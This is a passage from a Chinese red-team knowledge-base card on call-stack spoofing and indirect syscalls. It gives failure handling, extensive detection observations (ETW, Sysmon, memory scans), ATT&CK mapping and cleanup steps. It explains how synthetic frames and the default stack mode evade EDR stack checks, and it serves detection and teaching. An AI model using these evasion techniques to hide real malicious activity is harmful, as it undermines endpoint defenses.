| 合成栈余量不足、越出 TEB 栈界、`topRsp - StackLimit < 32 KiB`、距参考 `RSP` <16 KiB、页未提交/`PAGE_GUARD`/不可写 | `stack.reject` → `fatal` | 3 / `E_VERIFY` | 在写合成栈槽或跳转前拒绝；RAII 释放已申请的跳板页/句柄 |
| 返回槽或 RBP 槽与 `RestoreStub` 槽、`[topRsp+8]`、栈参数槽重叠，或链槽越界 | `chain.reject` → `fatal`（`StackWipe` 析构清零窗口） | 3 / `E_VERIFY` | 槽位区间交叠检查拒绝；不写半条未验证链就跳转 |
| 构建期桩/叶桩探测落点不符，或 `verifySyntheticChain` 发现 `Rip`/`Rsp`/`Rbp`/`.pdata` 归属与模型不符 | `chain.reject` → `fatal`（栈窗口被清零） | 3 / `E_VERIFY` | 例如未来系统 ntdll 桩带额外栈调整导致展开后 `Rsp != topRsp + 8` 时安全失败关闭 |
| 窗口内发生访问违例等可恢复异常且 VEH 成功执行一次 | `veh.exception`（含 `code`）→ `veh.restore` → `fatal` | 3 / `E_VERIFY` | `SpoofVeh` 恢复原 `RSP`/`Rip`/`Rbp` 并置 `RAX=0xC0000409` 继续执行，C++ 立即关 `InWindow`、移除 VEH；不当作成功调用 |
| 其他目标 `NTSTATUS` 失败（非 `0xC0000022` 且 `int32_t < 0`）或 `PBI` 输出长度/PEB 校验失败 | `spoof.done` 之前抛错 → `fatal`（栈窗口已由 `StackWipe` 清零、RX 页已释放） | 3 / `E_VERIFY` | `RestoreStub` 已保证 CPU 回到原 C++ 栈，失败不会卡在合成栈上 |
| `STATUS_ACCESS_DENIED`（`0xC0000022`） | `fatal`（`STATUS_ACCESS_DENIED`） | 4 / `E_PERM` | 配置读取、`VirtualAlloc`/`VirtualProtect`/`CreateEventW` 返回 `ERROR_ACCESS_DENIED` 或目标 `Nt*` 返回 `0xC0000022` 时均归此短码；本卡默认对当前进程伪句柄查询通常不会触发 `0xC0000022`，保留该分支供权限对照 |
| 参数非法/白名单外目标/帧列表格式错/深度越界/显式配置不存在/日志级别非枚举 | 已输出 WARN（若有）+ `fatal`（短码 `E_ARG`） | 1 / `E_ARG` | `loadConfig` 在任何内存页分配与栈操作前终止 |
| JSON 语法/BOM/非 UTF-8/NUL/重复键/嵌套/超 1 MiB（`E_JSON`）或已知字段 JSON 类型不符/环境变量数字解析失败（`E_VERIFY`） | `fatal`（`err` 分别为 `E_JSON` 或 `E_VERIFY`） | 3 / `E_JSON` / `E_VERIFY` | 不回显配置值，只给固定英文错误摘要 |
| 配置文件非权限 I/O 失败、`Rtl*` 导出缺失、`VirtualAlloc`/`VirtualProtect`/`CreateEventW` 非权限失败、VEH 安装失败、自检机器码编码自检不符 | `fatal`（`E_INTERNAL`） | 2 / `E_INTERNAL` | 非权限、非配置参数类的内部环境/分配失败统一归 2 |
| 不可恢复窗口故障：CET 强制开启下 `#CP` 快速失败（`0xC0000409` 进程直接终止）、`--alloc-stack` 下 RSP 越出 TEB 导致内核异常派发失败或栈破坏 | 可能只有崩溃前 `spoof.begin`，缺 `spoof.done`/`fatal`；系统日志 Application Error 1000 / WER 1001 | 进程异常终止（无程序退出码或 `0xC0000409`/`0xC0000005`/`0xC00000FD`） | VEH 只兜底一次普通用户态异常且要求异常能正常派发到用户栈；这类终止属于教学演示的边界观测，用隔离虚拟机快照回滚 |

## 对应检测观测

本节的判据依据库内 [调用栈欺骗：检测映射](../../../../检测响应/终端检测机制深挖/调用栈欺骗/检测映射.md)、[直接与间接系统调用：检测映射](../../../../检测响应/终端检测机制深挖/直接与间接系统调用/检测映射.md) 与 [ETW StackWalk 文档](../../../../检测响应/终端检测机制深挖/调用栈欺骗/上游原文/win32/desktop-src/ETW/stackwalk.md)，并结合本卡具体布局推导；**未做靶场实测**，阈值与规则 UUID 均不虚构。

### 1. 清单行三项核心观测逐条落地

1. **线程调用栈出现不与真实调用路径对应的帧**。
   - 本卡伪造链的 `Rip` 依次是 ntdll 网关 `syscall` → 私有匿名 RX 页里的 `RestoreStub`（无 `.pdata` 叶桩）→ `<FAKE_FRAME_FUNCS>` 前 `depth` 个函数的函数体返回点 → `0`。窗口内抓到的栈最顶返回地址落在**私有匿名可执行页**（`VirtualQuery` 显示 `MEM_PRIVATE`，不属于 `ntdll.dll`/`kernel32.dll` 任何映像段），而它下面紧接的却是系统 DLL 起始/中间函数帧——真实代码里系统函数不会 `call` 一段无导出、无 `.pdata` 的匿名页后立刻展开成 `BaseThreadInitThunk`。若采样时刻恰好落在 `ExecSyscallStub`（同为私有页，但位于 `ntdll` `syscall` 之下）执行期间，栈顶会出现**返回地址指向私有可执行内存且无模块归属**的典型匿名帧。
   - 中间伪造帧虽然取自真实函数的 `call` 下一条指令，能骗过「返回地址前一条指令是不是 `call`」这种单帧静态检查，但它们之间**并不构成真实调用关系**：例如当前线程原本在 `runLive` → `PivotStub` 调用树中，栈上却凭空变成 `BaseThreadInitThunk` 直接调用某个与线程启动无关的位置，随后接 `RtlUserThreadStart` 并立即截断为 `0`，下方（更老帧方向）本应有的 `runLive` 所在 EXE 模块帧消失。防守方可用 `RtlVirtualUnwind` 逐帧复算并比对相邻帧的函数调用图可达性、检查返回地址是否落在合理函数中部而非硬凑偏移。
   - 观测数据源与窗口限制：ETW `StackWalk`（见下节）或 EDR 在钩子/内核回调里主动抓栈时**只有采样时刻落在极短的 `spoof.begin`→`stack.zeroed` 窗口内才能抓到假链**（窗口主要为一次系统调用耗时，通常是微秒级）。窗口外同一线程相邻采样事件会呈现「栈深正常 → 窗口内突变为 3–6 层固定系统帧 → 窗口外立刻恢复真实栈深」的**帧数/深度突变**，且突变前后的线程 ID、`StartAddress` 完全相同。把 `--selftest` 与正式模式对照即可证明：只读预校验本身不改变线程真实调用栈。

2. **栈上出现 `kernel32!BaseThreadInitThunk` / `ntdll!RtlUserThreadStart` 返回地址但线程起始地址不符**。
   - Windows x64 线程启动的真实链底结构由内核记录的用户态起始地址与 `RtlUserThreadStart`/`BaseThreadInitThunk` 包装关系决定：对于 `CreateThread` 创建的普通工作线程，真实链底最终收敛到线程入口（经 `BaseThreadInitThunk`/`RtlUserThreadStart` 包装），且 `StartAddress`（如 `NtQueryInformationThread` 的 `ThreadQuerySetWin32StartAddress` 或内核 `ETHREAD` 记录的起始地址）与 `RtlUserThreadStart` 参数/栈上保存的入口地址一致。
   - 本卡无论当前线程是不是 `RtlUserThreadStart` 调用链上的正常工作线程，都把这两个帧**无条件插到当前 C++ 调用树上方**并紧跟 `0` 终止槽：一是若实验在**非标准线程**（如测试宿主自建上下文执行器）或主线程的特殊上下文中运行，或自定义 `<FAKE_FRAME_FUNCS>` 把顺序调换/替换为其他函数，伪造链底与内核记录的 `Thread StartAddress` 不匹配；二是即使伪造帧选的就是默认 `BaseThreadInitThunk, RtlUserThreadStart`，它们出现的**层级位置**错了——它们出现在距离当前 `topRsp` 仅数十到数百字节的极近位置（紧接一层匿名 `RestoreStub` 叶帧之上），而不是真实线程栈底（距当前 C++ 活动栈帧通常有数十到数百 KiB 的调用链帧）；三是用 `RtlLookupFunctionEntry`/`UnwindData` 复算 `RtlUserThreadStart` 帧展开后的下一返回地址是 `0`（人为 `push 0`/写 `0` 截断），而正常系统线程在 `RtlUserThreadStart` 之后是由系统初始 thunk 接住或按系统固定初始帧终止的特定布局，可对比干净工作线程栈底模板识别。

3. **栈指针范围异常**。
   - `--alloc-stack` 模式是最直接的对照：在 `syscall` 执行瞬间，CPU `RSP = synthTopRsp` 落在 `VirtualAlloc` 的私有数据页中，**不在当前线程 TEB 的 `StackLimit..StackBase` 区间内**（用 `GetCurrentThreadStackLimits` 或读取 TEB `NT_TIB.StackBase`/`StackLimit` 判定；也可与 `NtQueryInformationThread` 返回的 `TebBaseAddress` 交叉核对）。内核栈回溯器、ETW StackWalk 的内核态 `StackWalk` 走查会校验用户栈地址范围，发现 `RSP` 越出线程栈界时可能**提前停止回溯**（于是采样结果只看到内核侧/ntdll 前一两帧就断掉，根本看不到伪造帧），或把伪帧所在私有页判为异常栈区。内核在执行系统调用拷贝第 5+ 个栈参数（`[RSP+0x28]`）时若目标页不可读/跨保护页会返回 `STATUS_ACCESS_VIOLATION` 或栈溢出状态；本卡自建页本身可读，参数槽在页内，所以这一内核参数路径在默认分配 64 KiB 页且对齐良好时通常可正常读取，而回溯器截断和 `RSP` 范围检查异常仍然存在。
   - 默认当前栈预留区模式下 `RSP` 保持在 TEB `StackLimit..StackBase` 内（本卡刻意让这一模式**不触发**简单 TEB 越界告警，展示攻击者如何用默认栈预留区规避「`RSP` 不在栈内」这一条检测），此时应改看 **`RSP` 与当前调用上下文深度不符**：`topRsp` 位于活跃 C++ 帧下方约 64 KiB 处（`refRsp - topRsp` 大于 64 KiB），且链上所有帧都压缩在几十至几百字节内、上方没有任何真实 EXE 调用者帧。栈页属性方面本卡刻意不跨 `PAGE_GUARD` 页写入（预检已排除），所以栈页保护属性本身正常，不能把「栈页非可写/有保护页」当作本卡的必然特征。

### 2. 与间接系统调用、内存和异常相关的补充观测（栈伪造掩盖不了的部分）

- **`syscall` RIP 在 ntdll 内，但调用路径脱同步（Direct/Indirect Syscall 联合判据）**：本卡把 `ExecSyscallStub` 末尾改为 `jmp r11` 直接跳入目标桩 `0F 05 C3` 网关，因此 `syscall` 指令地址确实位于 `ntdll.dll` `.text` 内（优于把 `syscall` 指令拷进私有页的 Direct Syscall）。但仍有三项不一致：① `syscall` RIP 落在桩中段偏移 `+8`（`4C 8B D1 B8 xx xx 00 00` 之后）而非 `ntdll!Nt*` 导出函数首地址（经包装函数正常调用时内核入口 `Rip` 也在 `+8`，故单看 `+8` 不够；要看的是**返回地址链**与包装调用栈）；② 若目标 `Nt*` 入口原本有用户态钩子（`E9` 跳到安全产品用户态 DLL），直接读 SSN/借邻居网关并跳入桩内 `0F 05` 会**绕过入口钩子的执行计数**（EDR 用户态钩子命中日志与内核看到的 `Nt*` syscall 次数不一致），同时若 SSN 由邻居投票推算（`method=neighbor`）说明现场存在用户态 inline hook，这本身就是对抗信号；③ 若发生 `gate.borrow` 借用邻居网关，内核或采样器看到的 `syscall` 所在桩地址对应的 `mov eax, imm` 常量与 `EAX` 实际传入的 SSN **不相等**（见 [直接与间接系统调用检测映射](../../../../检测响应/终端检测机制深挖/直接与间接系统调用/检测映射.md) 第 3 节），且 `[rsp]` 处虽然指向 `RestoreStub`（不是 ntdll `syscall;ret` 附近的正常返回点——正常调用时 `syscall;ret` 的 `ret` 返回地址应回到 ntdll `Nt*` 包装函数调用者，而本卡返回到私有匿名页 `RestoreStub`），在 `syscall` 入口内核快照或 EDR 钩取点直接读取 `[Rsp]` 就会发现返回地址不在调用该 `Nt*` 的 `ntdll`/正常模块函数体内。
- **ETW-TI 与内核回调的视野边界**：ETW-TI 或内核系统调用回调记录的事件主体字段（调用进程 PID、线程 TID、目标句柄/进程、参数值）**不受用户态栈伪造影响**；事件附带的用户栈字段若由内核在 `syscall` 时刻按上述链回溯，则可能包含假链（也可能因 `RestoreStub` 叶桩无 `.pdata` 而在 `RestoreStub` 上方解析到 `F[0]` 后正常展开）。注意 **ETW-TI 进程句柄访问事件（如 `ProcessAccess`）通常针对跨进程句柄访问**：本卡默认 `NtQueryInformationProcess` 使用自身进程伪句柄、`NtClose` 关闭自身事件，很多 ETW-TI `ProcessAccess` 策略根本不记录这种非敏感本进程查询。要在靶场稳定看到栈，首选自己开 ETW 会话启用 `EVENT_ENABLE_PROPERTY_STACK_TRACE` 采集与本进程相关的用户态/内核事件栈，或用 EDR/ETW 栈采样在密集循环触发窗口时采样（防守实验可在隔离靶场写一个无害高频重复调用本卡窗口逻辑的测试包装器对照，本卡单次执行默认只跑一发）。库内参考：[ETW 架构与绕过检测映射](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/检测映射.md) 与 [内核回调与驱动检测映射](../../../../检测响应/终端检测机制深挖/内核回调与驱动检测/检测映射.md)。
- **Sysmon 适用边界（防止误判观测源）**：本卡不创建远程线程、不做跨进程内存访问。因此：
  - **EID 1（Process Create）**：能看到 `smwframe.exe` 进程启动；若操作者把 `--pivot addsp --alloc-stack --fake-funcs ...` 等参数放在命令行，参数明文出现在 `CommandLine` 字段；若用环境变量或 `cskf.json` 注入参数则命令行不含伪造参数细节。
  - **EID 7（Image Loaded）**：默认帧模块 `kernel32.dll`/`ntdll.dll` 早已加载，不产生新 EID 7；仅当 `<FAKE_FRAME_FUNCS>` 指定尚未加载的 System32 DLL（经 `LoadLibraryExW` 加载）时出现对应 `ImageLoaded` 记录。
  - **EID 8（CreateRemoteThread）/ EID 25（ProcessTampering）**：本卡不涉及，预期无事件。
  - **EID 10（ProcessAccess）与 `CallTrace` 字段**：Sysmon EID 10 针对**跨进程**句柄访问，且须在 Sysmon 配置中开启 `calltrace` 选项才会填 `CallTrace`（格式为 `模块+偏移` 文本列表，配置示例与字段说明见 [Sysmon日志采集 README](../../../../检测响应/Sysmon日志采集/README.md) 和 `检测映射.md` 第 2.2 节）。因此本卡默认本进程测试**通常不产生 EID 10**，不能把「没抓到 Sysmon 10 CallTrace」当作栈伪造未发生或已生效的证据；`CallTrace` 判据适用于把同类伪造链用于跨进程句柄访问的组合场景（如 R-C2X-161 所在场景）。
- **ETW StackWalk 精确启用与解码**：本地归档官方文档 [stackwalk.md](../../../../检测响应/终端检测机制深挖/调用栈欺骗/上游原文/win32/desktop-src/ETW/stackwalk.md) 标明 `StackWalk` 类属于 MSNT_SystemTrace（GUID `{def2fe46-7bd6-4b80-bd94-f57fe20d0ce3}`），**事件类型值为 32**，数据类为 `StackWalk_Event`（含 `StackProcess`、`StackThread` 字段与地址数组）。启用方式按事件类型区分：内核事件栈追踪用 `TraceSetInformation` 指定内核事件与栈类型；其他提供程序事件要在 `ENABLE_TRACE_PARAMETERS` 的 `EnableProperty` 设置 `EVENT_ENABLE_PROPERTY_STACK_TRACE`（否则默认无栈字段，`StackWalk` 伴随事件也不会产生）。解码时先把 `StackWalk` 事件与触发它的主事件按时间/线程配对，再对每个地址用 `RtlLookupFunctionEntry` + 符号表解析模块与函数偏移；若出现指向匿名私有页顶帧、栈深度与同线程前序事件大幅跳变，即为高价值线索。
- **内存扫描与私有可执行页**：① 本卡跳板页经 `VirtualAlloc(MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE)` 后 `VirtualProtect(..., PAGE_EXECUTE_READ)` 转换而来：在线/离线内存扫描会看到一块 `Type = MEM_PRIVATE`（非 `MEM_IMAGE`）的可执行内存区，内部含 `movabs r11, <g_ctx 地址>`、`4C 8B D1`（`mov r10, rcx`）、`41 FF E3`（`jmp r11`）和 `C3` 序列；② 跳板页大小 64 KiB 中有大量未写入的 `0x00` 填充，三段代码集中在页首 `0xC00` 字节内；③ 运行结束后 `codePg.freeNow()` 已释放该页，所以事后内存转储若晚于进程退出或页释放，将只能看到栈上的残留痕迹——而本卡正常结束后连栈预留区也已 `SecureZeroMemory` 清零，因此**事后离线内存扫描基本扫不到完整伪造栈**，必须在窗口内或崩溃现场（未执行清理 `sw.run()` 时的内存转储）扫描栈页上的「指向 `BaseThreadInitThunk`/`RtlUserThreadStart` 函数体中部的连续 qword + 相邻 `0` 终止符 + 非系统栈底偏移」组合。扫描方向可对照 [调用栈欺骗检测映射](../../../../检测响应/终端检测机制深挖/调用栈欺骗/检测映射.md) 第 2.3 节与 [YARA 文件规则说明](../../../../检测响应/YARA文件规则/README.md)（注意 YARA 不擅长运行时跨页 `.pdata` 一致性校验，运行时栈复算更适合自定义脚本/调试器扩展）。
- **CET / 异常与崩溃侧观测**：本卡代码在查询到 `EnableUserShadowStack` 或策略未知时主动退出 3 拒绝执行，所以按代码正常运行不会产生 `#CP`；只有在靶场用外部手段强制绕过预检或强制开启影子栈时，合成栈 `ret` 才会与硬件影子栈不一致触发 `#CP`，通常表现为 `0xC0000409`（`STATUS_STACK_BUFFER_OVERRUN`）进程快速终止且 VEH 无法恢复。VEH 未恢复成功的普通访问违例（`0xC0000005`）或栈溢出（`0xC00000FD`）在 Windows 事件日志中对应 Application Error **Event ID 1000**（`Application Error`）与 Windows Error Reporting **Event ID 1001**（故障存储段/异常码字段）；这类日志证明「进程在测试窗口崩溃」，不直接保存伪造链内容，需结合现场转储与程序自产 `spoof.begin`/`veh.exception` 时间线定位。

### 3. ATT&CK 编号回填与库内检测映射

- **主编号：`T1106` — Native API**（按清单行指定回填）。本卡最终调用内核原生接口 `NtQueryInformationProcess`（`ProcessBasicInformation`）或 `NtClose`，并手工在 `RCX/RDX/R8/R9` 与 `R10` 装配参数、`EAX` 装载 SSN，通过 ntdll 内 `syscall` 进入系统调用层而不经 `kernel32.dll` Win32 包装函数；与库内 [T1620-T1106 反射加载与本机 API 执行注释](../../../../检测响应/内存驻留与进程执行/T1620-T1106-反射加载与本机API执行注释.md) 对原生 API 执行路线的归类一致（AtomicRedTeam 测试说明另见库内归档 [T1106.md](../../../../检测响应/内存驻留与进程执行/AtomicRedTeam/atomics/T1106/T1106.md)）。注意 `T1106` 只覆盖原生 API 调用本身，不涵盖栈帧伪造。
- **调用栈伪造关联 ID 回填**（明确事实：MITRE ATT&CK 目前没有名为「Call Stack Spoofing」或「Call Stack Spoofing」对应的独立子技术编号，因此以下按战术意图关联回填，不把关联当成官方一一对应）：
  - **`T1562`（Impair Defenses）/ `T1562.001`（Disable or Modify Tools）**：与库内同主题代码卡 [R-C2X-36 调用栈伪造](../../../../检测响应/免杀与终端规避/代码卡/规避/spoof/调用栈伪造.md) 的回填口径保持一致，理由是把伪造栈用于削弱 EDR/日志栈回溯这一检测能力的有效性（归入 `Defense Evasion` 战术下的 `T1562` 规避防御大类）。**边界说明**：`T1562.001` 的名称是「Disable or Modify Tools」，本卡代码**并没有**禁用、卸载、停止或修改任何安全工具，因此检测工程上若只把 `T1562.001` 当作「停止服务/改安全工具配置」规则标签使用，本卡不应触发该类规则；在台账里建议同时标注「`T1562` 家族战术意图关联（仅栈遥测规避，无工具篡改行为）」，避免名称误导。
  - **`T1027`（Obfuscated Files or Information）**：作为辅助关联回填，理由是隐藏/混淆真实的函数调用来源与调用栈路径信息，使基于调用上下文的分析看到伪造来源。
  - 若后续教学实验把同类合成栈与进程注入（跨进程线程或上下文改写）组合，常一并关联 `T1055`（Process Injection）及相应子技术；本卡自身只在**本进程当前线程**栈上做临时切换，**不关联** `T1055` 作为主/辅标签，组合场景可参考 [T1055 子技术对照注释](../../../../检测响应/内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)。
- **库内检测映射与参考资料相对链接**（已核对存在）：
  - [调用栈欺骗：机制与源码拆解](../../../../检测响应/终端检测机制深挖/调用栈欺骗/机制与源码拆解.md) 与 [调用栈欺骗：检测映射](../../../../检测响应/终端检测机制深挖/调用栈欺骗/检测映射.md)（观测层次、CallTrace、栈页范围、`.pdata` 校验、复算与 YARA/Sigma 方向）。
  - [直接与间接系统调用：检测映射](../../../../检测响应/终端检测机制深挖/直接与间接系统调用/检测映射.md)（`syscall` RIP 归属、桩 SSN 与 `eax` 一致性、返回地址检查、用户态钩子绕过与内核回调不受栈伪造影响的边界）。
  - [ETW 架构与绕过：检测映射](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/检测映射.md)（ETW 会话、`EVENT_ENABLE_PROPERTY_STACK_TRACE` 与提供程序栈采集边界）、[内核回调与驱动检测：检测映射](../../../../检测响应/终端检测机制深挖/内核回调与驱动检测/检测映射.md)（内核回调独立可见性）。
  - [T1620-T1106 反射加载与本机 API 执行注释](../../../../检测响应/内存驻留与进程执行/T1620-T1106-反射加载与本机API执行注释.md)、[Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)、[T1055 子技术对照与关键命令注释](../../../../检测响应/内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)。
- **Sigma / YARA 规则编号与 UUID 的诚实回填说明**：核对库内 [Sigma规则 README](../../../../检测响应/Sigma规则/README.md) 可见当前只收录 4 篇规则编写指南（PowerShell 4688、服务路径 7045、失败登录关联、五分钟服务路径统计）与目录说明，**没有已提交的运行时调用栈伪造 Sigma 规则及可核验的规则 `id` UUID**；[YARA文件规则 README](../../../../检测响应/YARA文件规则/README.md) 同样只作目录规范说明。因此本卡**不编造 Sigma 规则名、规则 UUID 或命中阈值**，只给出可在靶场验证的字段条件草案方向：
  - 进程启动侧 Sigma（如基于 Security 4688 或 Sysmon EID 1）：`CommandLine` 同时含本卡特征参数组合（例如 `Image` 结尾为自建测试二进制名且 `CommandLine` 含 `--alloc-stack` 或 `--pivot` 与 `--fake-funcs`）——只作靶场实验自检测试规则的粗糙锚点，实战中攻击者改名/改用环境变量即失效，生产价值低。
  - 行为/栈侧规则（若靶场 EDR/Sysmon 转发带栈字段的遥测）：对带栈事件先做离线 `.pdata` 复算脚本判定（每帧 `RtlLookupFunctionEntry` + `RtlVirtualUnwind` 与相邻记录 `Rsp` 差值一致性、`StackBase/StackLimit` 范围、`Thread StartAddress` 与链底一致性），再把「连续窗口内栈深突变 + 顶层返回地址在私有非映像内存」作为关联条件；具体字段名（如不同 Sysmon 版本的 `CallTrace`/`Calltrace` 拼写）、事件通道名、频率阈值与正式 Sigma `id` UUID 一律标为 **待靶场实测回填**，不在本文伪造。

## 清理与回滚

- **程序内已内置的清理（无需人工补做，代码路径可逐行核对）**：
  - 正常返回：`RestoreStub` 已把 CPU `RSP`/`RBP` 复位为 `PivotStub` 入口保存值，C++ 紧接着置 `g_ctx.InWindow = 0` 并调用 `RemoveVectoredExceptionHandler` 撤除 VEH；随后用 `SecureZeroMemory` 清零当前线程栈上的合成窗口（`StackWipe::run`）并释放 `--alloc-stack` 64 KiB 页（释放前再次清零）与跳板 RX 页（`VirtualFree(..., MEM_RELEASE)`）。
  - 抛出 `CardError` 失败路径：`StackWipe` 析构负责清零当前栈合成窗口；`MemRegionGuard` 析构对跳板页和自建栈执行释放（自建栈先清零）；`HandleGuard` 析构在 `NtClose` 尚未成功关闭句柄时调用 `CloseHandle` 关闭自建测试事件，成功后已把 `hg.h` 置空避免二次关闭。在跳转前任何失败都未切换过 `RSP`，线程栈始终处于正常状态。
  - VEH 恢复路径：若窗口内异常被 `SpoofVeh` 捕获并拉回 C++，代码先关 `InWindow` 再撤 VEH，随后因 `VehCount != 0` 抛 `CardError(3, "E_VERIFY", ...)`，进入与上述完全相同的 RAII 栈清零与页释放路径。
  - **未清零的全局静态残留**：`g_ctx` 与 `g_restoreCtx` 位于 EXE `.data` 全局区，本程序运行结束**没有**显式清零这两个结构（其中保存的是函数 RVA/网关地址、参数值、测试缓冲值，不含密钥），它们随进程退出自动销毁。若在同一长驻测试宿主进程内反复调用后希望内存扫描也看不到参数残留，可在测试宿主中在 `runLive()` 返回后再调用 `SecureZeroMemory(&g_ctx, sizeof(g_ctx)); SecureZeroMemory(&g_restoreCtx, sizeof(g_restoreCtx));`（单文件程序退出前无需额外处理）。
- **不需要做的系统回滚（本卡刻意未触碰）**：本卡不修改 `ntdll.dll`/`kernel32.dll` 代码字节、不解钩、不改 `.pdata` 目录内容、不注册动态函数表（未调用 `RtlAddFunctionTable`）、不创建远程线程、不修改任何第三方进程、不写注册表、不修改系统缓解策略或内核结构，故不存在「还原被改系统 DLL/注册表项/驱动状态」一类回滚步骤。若 `LoadLibraryExW` 因自定义 `<FAKE_FRAME_FUNCS>` 加载过额外 System32 DLL，缓存视图刻意不 `FreeLibrary`（防止悬空 `.pdata` 指针），进程退出时系统自动卸载。
- **异常终止或进程崩溃后的靶场回滚**：若窗口内发生 VEH 无法恢复的异常（如 `--alloc-stack` 下 RSP 越出 TEB 导致异常派发失败）或外部强制 CET 引起 `#CP` 进程终止，关闭残留 `smwframe.exe` 测试进程，检查靶场任务管理器/进程列表确认无同名残留进程；推荐实验前对隔离虚拟机打快照，异常终止或状态不确定时直接回滚快照，不手工修补栈内存或 `ntdll`。
- **删除测试文件与编译产物**：在隔离靶场临时目录删除编译生成的 `smwframe.exe`、`SilentMoonwalk栈帧构造.obj`，以及临时配置 `cskf.json` 与重定向日志 `verify.jsonl`（或其他自定义 `.jsonl` 日志副本）。仓库工作区只应保留本卡 Markdown `知识库/网络流量/控制通道与远程任务/代码卡/spoof/SilentMoonwalk栈帧构造.md`，不把 `.exe`/`.obj`/`.pdb`/日志/配置样本提交入库；提取出的 `SilentMoonwalk栈帧构造.cpp` 临时副本也放在仓库外靶场目录并在用后删除。
- **清除四层注入中的临时环境变量**：PowerShell 执行 `Remove-Item -Path Env:CSKF_CONFIG,Env:CSKF_LOG_LEVEL,Env:CSKF_TARGET_NT_FUNCTION,Env:CSKF_FAKE_FRAME_FUNCS,Env:CSKF_STACK_SPOOF_DEPTH -ErrorAction SilentlyContinue`；Bash 执行 `unset CSKF_CONFIG CSKF_LOG_LEVEL CSKF_TARGET_NT_FUNCTION CSKF_FAKE_FRAME_FUNCS CSKF_STACK_SPOOF_DEPTH`。复验 `Get-ChildItem Env:CSKF_*`（或 `env | grep '^CSKF_'`）无输出。
- **恢复观测配置与采集会话**：若测试前临时调整过 Sysmon 配置（如开启 `calltrace`）或启动自建 ETW 会话采集 `StackWalk`/`EVENT_ENABLE_PROPERTY_STACK_TRACE`，用测试前导出的备份 Sysmon 配置恢复原配置（`sysmon64.exe -c backup.xml` 或对应架构可执行文件路径），用 `logman stop <会话名> -ets` 停止自建 ETW 会话并删除不再需要的 `.etl` 原始文件；需归档分析的 `.evtx`/`.etl`/`.jsonl` 证据先复制到防守分析机并记录哈希，再清理靶场临时副本，不删除系统原有默认事件日志通道中的其他业务日志。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)（「代码卡」一节：卡头 7 字段、占位符、分段与注释、构建/校验与收尾四节）、[写作规范](../../../../../项目文档/写作规范.md)、[代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02：占位符四层注入、扁平 JSON 约束、JSON Lines 字段与脱敏、退出码 0–4 与 `E_*` 短码、SDK/MSVC 基线）。
- [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)：R-C2X-213 清单行（调用链步骤、`<TARGET_NT_FUNCTION>`/`<FAKE_FRAME_FUNCS>`/`<STACK_SPOOF_DEPTH>` 占位符、失败分支与三项检测观测及 ATT&CK/映射回填要求）。按任务边界只写本卡 Markdown，未改清单或 README。
- [调用栈欺骗：机制与源码拆解](../../../../检测响应/终端检测机制深挖/调用栈欺骗/机制与源码拆解.md)、[调用栈欺骗：检测映射](../../../../检测响应/终端检测机制深挖/调用栈欺骗/检测映射.md)、[专题 README](../../../../检测响应/终端检测机制深挖/调用栈欺骗/README.md)：`.pdata`/`RUNTIME_FUNCTION`/`UNWIND_INFO` 回溯机制、Desync 与 Synthetic 路线、尾声判定、`SET_FPREG` 处理与观测判据。
- 上游拆解注释（只读对照，未复制代码）：[SilentMoonwalk-帧解析与路径选择注释](../../../../检测响应/终端检测机制深挖/调用栈欺骗/拆解注释/SilentMoonwalk-帧解析与路径选择注释.md)、[SilentMoonwalk-DesyncSpoofer.asm注释](../../../../检测响应/终端检测机制深挖/调用栈欺骗/拆解注释/SilentMoonwalk-DesyncSpoofer.asm注释.md)、[SilentMoonwalk-SyntheticSpoofer.asm注释](../../../../检测响应/终端检测机制深挖/调用栈欺骗/拆解注释/SilentMoonwalk-SyntheticSpoofer.asm注释.md)、[VulcanRaven-合成调用栈注释](../../../../检测响应/终端检测机制深挖/调用栈欺骗/拆解注释/VulcanRaven-合成调用栈注释.md)。
- [直接与间接系统调用：检测映射](../../../../检测响应/终端检测机制深挖/直接与间接系统调用/检测映射.md)：SSN 解析、借用网关导致 RIP 桩 SSN 与 `eax` 不一致、`syscall` RIP 与返回地址判据；[ETW 架构与绕过：检测映射](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/检测映射.md) 与 [内核回调与驱动检测：检测映射](../../../../检测响应/终端检测机制深挖/内核回调与驱动检测/检测映射.md)：ETW 栈追踪启用与内核侧独立可见性。
- 相邻代码卡与映射：[R-C2X-208 FreshyCalls 排序解析 SSN](../syscall/FreshyCalls排序解析SSN.md)、[R-C2X-209 TartarusGate 跳转提取 SSN](../syscall/TartarusGate跳转提取SSN.md)、[R-C2X-210 RecycledGate 复用网关](../syscall/RecycledGate复用网关.md)、[R-C2X-211 间接系统调用桩](../syscall/间接系统调用桩.md)、[R-C2X-161 间接系统调用与栈伪造注入](../间接系统调用与栈伪造注入.md)、[R-C2X-36 调用栈伪造](../../../../检测响应/免杀与终端规避/代码卡/规避/spoof/调用栈伪造.md)（VEH 恢复原栈并返回 `NTSTATUS`、CET 策略拒绝与 `T1562` 关联口径对照；本卡独立重写且修正了参考卡中未实测的 8 参 `RtlVirtualUnwind` 调用写法，统一按 x64 7 参调用）。
- [T1620-T1106 反射加载与本机 API 执行注释](../../../../检测响应/内存驻留与进程执行/T1620-T1106-反射加载与本机API执行注释.md)、[T1055 子技术对照与关键命令注释](../../../../检测响应/内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)、[Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)、[Sigma规则 README](../../../../检测响应/Sigma规则/README.md)、[YARA文件规则 README](../../../../检测响应/YARA文件规则/README.md)。
- [上游原文说明](../../../../检测响应/终端检测机制深挖/调用栈欺骗/上游原文/README.md) 与 [SHA256SUMS.txt](../../../../检测响应/终端检测机制深挖/调用栈欺骗/上游原文/SHA256SUMS.txt)、[来源说明：调用栈欺骗](../../../../参考资料/来源说明/红队与对抗/调用栈欺骗.md)：上游固定提交、SHA-256 清单、许可全文路径与未执行声明（库内归档日期 2026-12-20）。

### 官方文档与上游出处（上游库内归档取得 2026-12-20，本卡静态核对 2026-12-23）

